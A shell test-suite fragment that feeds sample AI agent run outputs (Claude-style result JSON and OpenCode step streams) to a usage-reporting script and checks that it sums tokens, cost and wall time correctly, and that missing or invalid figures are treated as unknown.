run usage '[{"type":"system","subtype":"init","model":"claude-opus-5-5"},
 {"type":"result","subtype":"success","is_error":false,"num_turns":12,"total_cost_usd":2.75,"duration_ms":125400,
  "usage":{"input_tokens":1,"output_tokens":1},
  "modelUsage":{"claude-opus-5-5":{"inputTokens":1000,"outputTokens":300,"cacheReadInputTokens":5000,"cacheCreationInputTokens":200,"costUSD":2.5},
                "claude-sonnet-5":{"inputTokens":100,"outputTokens":50,"costUSD":0.25}}}]'
check "total_cost_usd and duration_ms are extracted" jq -e '.result.total_cost_usd == 2.75 and .result.duration_ms == 125400' "$TMP/usage/diagnostics.json"
check "input tokens sum every model, cache reads and writes included" jq -e '.usage.input_tokens == 6300' "$TMP/usage/diagnostics.json"
check "output tokens sum every model" jq -e '.usage.output_tokens == 350' "$TMP/usage/diagnostics.json"
check "wall time is in whole seconds" jq -e '.usage.wall_seconds == 125' "$TMP/usage/diagnostics.json"
check "the cost is the run's own" jq -e '.usage.cost_usd == 2.75' "$TMP/usage/diagnostics.json"
check "usage.json carries the envelope's usage shape" jq -e '. == {"input_tokens":6300,"output_tokens":350,"wall_seconds":125,"cost_usd":2.75}' "$TMP/usage/usage.json"
check "usage.json validates against the schema's usage" python3 -I "$VALIDATE" "$SCHEMA#usage" "$TMP/usage/usage.json"
check "the tokens reach the job summary" grep -q '| tokens | in 6300, out 350 |' "$TMP/usage.md"
run usagefb '[{"type":"result","is_error":false,"duration_ms":2600,
  "usage":{"input_tokens":40,"output_tokens":7,"cache_read_input_tokens":60,"cache_creation_input_tokens":5}}]'
check "without modelUsage figures, the session's usage is the fallback" jq -e '.input_tokens == 105 and .output_tokens == 7 and .wall_seconds == 3' "$TMP/usagefb/usage.json"
check "no cost reported is null, never 0" jq -e '.cost_usd == null' "$TMP/usagefb/usage.json"
run usagenone '[{"type":"result","is_error":true,"total_cost_usd":0.1}]'
check "no token or time figure: usage.json is not written" test ! -e "$TMP/usagenone/usage.json"
check "…and diagnostics.json says unknown rather than 0" jq -e '.usage.input_tokens == null and .usage.wall_seconds == null' "$TMP/usagenone/diagnostics.json"
run usageneg '[{"type":"result","is_error":false,"duration_ms":-5,"total_cost_usd":-1,
  "modelUsage":{"m":{"inputTokens":-10,"outputTokens":"9"}}}]'
check "a negative or non-numeric figure is unknown, never stamped as 0" bash -c "jq -e '.usage.input_tokens == null and .usage.output_tokens == null and .usage.wall_seconds == null and .usage.cost_usd == null' '$TMP/usageneg/diagnostics.json' && test ! -e '$TMP/usageneg/usage.json'"
run usagemiss '[{"type":"result","is_error":false,"duration_ms":2000,"total_cost_usd":1,
  "modelUsage":{"a":{"inputTokens":10,"outputTokens":5},"b":{"outputTokens":7,"cacheReadInputTokens":3}}}]'
check "a model with no inputTokens makes the input count unknown: no usage.json" \
    bash -c "jq -e '.usage.input_tokens == null and .usage.output_tokens == 12' '$TMP/usagemiss/diagnostics.json' && test ! -e '$TMP/usagemiss/usage.json'"
run usagefbmiss '[{"type":"result","is_error":false,"duration_ms":2000,"usage":{"input_tokens":40,"cache_read_input_tokens":60}}]'
check "a session usage with no output_tokens: unknown, no usage.json" \
    bash -c "jq -e '.usage.input_tokens == 100 and .usage.output_tokens == null' '$TMP/usagefbmiss/diagnostics.json' && test ! -e '$TMP/usagefbmiss/usage.json'"
run usagenocache '[{"type":"result","is_error":false,"duration_ms":2000,"modelUsage":{"a":{"inputTokens":10,"outputTokens":5}}}]'
check "absent cache counts read as 0" jq -e '. == {"input_tokens":10,"output_tokens":5,"wall_seconds":2,"cost_usd":null}' "$TMP/usagenocache/usage.json"
runoc ocusage '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":4000,"part":{"cost":0.25,"tokens":{"input":100,"output":20,"reasoning":5,"cache":{"read":300,"write":10}}}}
{"type":"step_finish","timestamp":61600,"part":{"cost":0.5,"tokens":{"input":50,"output":10}}}' "openai/gpt-5.3-codex"
check "OpenCode usage sums each step, cache as input and reasoning as output" jq -e '. == {"input_tokens":460,"output_tokens":35,"wall_seconds":61,"cost_usd":0.75}' "$TMP/ocusage/usage.json"
runoc ocnotok '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":2000,"part":{"cost":0.25}}'
check "an OpenCode stream with no token figure writes no usage.json" test ! -e "$TMP/ocnotok/usage.json"
runoc ocmissin '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":2000,"part":{"cost":0.25,"tokens":{"input":100,"output":20}}}
{"type":"step_finish","timestamp":3000,"part":{"cost":0.25,"tokens":{"output":20,"cache":{"read":5}}}}' "openai/gpt-5.3-codex"
check "an OpenCode step with no input count: unknown, no usage.json" \
    bash -c "jq -e '.usage.input_tokens == null and .usage.output_tokens == 40' '$TMP/ocmissin/diagnostics.json' && test ! -e '$TMP/ocmissin/usage.json'"
runoc ocmissout '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":2000,"part":{"cost":0.25,"tokens":{"input":100,"reasoning":3}}}' "openai/gpt-5.3-codex"
check "an OpenCode step with no output count: unknown, no usage.json" \
    bash -c "jq -e '.usage.output_tokens == null and .usage.input_tokens == 100' '$TMP/ocmissout/diagnostics.json' && test ! -e '$TMP/ocmissout/usage.json'"

# A usage.json left in the output directory by an earlier run is never read
# as this run's: the script removes it before it reads anything.
mkdir -p "$TMP/usagestale"
echo '{"input_tokens":1,"output_tokens":1,"wall_seconds":1,"cost_usd":1}' > "$TMP/usagestale/usage.json"
run usagestale '[{"type":"result","is_error":true,"total_cost_usd":0.1}]'
check "a stale usage.json from an earlier run is removed" test ! -e "$TMP/usagestale/usage.json"
mkdir -p "$TMP/usagenofile"
echo '{"input_tokens":1,"output_tokens":1,"wall_seconds":1,"cost_usd":1}' > "$TMP/usagenofile/usage.json"
GITHUB_STEP_SUMMARY="$TMP/usagenofile.md" bash "$SCRIPT" "$TMP/absent-execution.json" "$TMP/usagenofile" 2>/dev/null
check "…and so is one beside a run with no execution file" test ! -e "$TMP/usagenofile/usage.json"
# A served model whose entry carries no count is a partial total, not a
# complete one: it is never filtered out before the sum.
run usageempty '[{"type":"result","is_error":false,"duration_ms":2000,"total_cost_usd":1,
  "modelUsage":{"a":{"inputTokens":10,"outputTokens":5},"b":{}}}]'
check "a modelUsage entry with no count beside a complete one: unknown, no usage.json" \
    bash -c "jq -e '.usage.input_tokens == null and .usage.output_tokens == null' '$TMP/usageempty/diagnostics.json' && test ! -e '$TMP/usageempty/usage.json'"
run usagetwo '[{"type":"result","is_error":false,"duration_ms":2000,
  "modelUsage":{"a":{"inputTokens":10,"outputTokens":5},"b":{"inputTokens":1,"outputTokens":2}}}]'
check "  while every entry complete is summed and written" \
    jq -e '. == {"input_tokens":11,"output_tokens":7,"wall_seconds":2,"cost_usd":null}' "$TMP/usagetwo/usage.json"
# A step_finish with no tokens object is a step whose count was not read.
runoc ocpartial '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":2000,"part":{"cost":0.25,"tokens":{"input":100,"output":20}}}
{"type":"step_finish","timestamp":3000,"part":{"cost":0.25}}' "openai/gpt-5.3-codex"
check "an OpenCode step_finish with no tokens beside one with them: unknown, no usage.json" \
    bash -c "jq -e '.usage.input_tokens == null and .usage.output_tokens == null' '$TMP/ocpartial/diagnostics.json' && test ! -e '$TMP/ocpartial/usage.json'"
runoc ocboth '{"type":"step_start","timestamp":1000}
{"type":"step_finish","timestamp":2000,"part":{"tokens":{"input":100,"output":20}}}
{"type":"step_finish","timestamp":3000,"part":{"tokens":{"input":1,"output":2}}}' "openai/gpt-5.3-codex"
check "  while every step with tokens is summed and written" \
    jq -e '.input_tokens == 101 and .output_tokens == 22 and .wall_seconds == 2' "$TMP/ocboth/usage.json"
check "a jq failure writes no usage.json" test ! -e "$TMP/jqfail/usage.json"

echo "  $PASS passed, $FAIL failed"
[ "$FAIL" -eq 0 ]
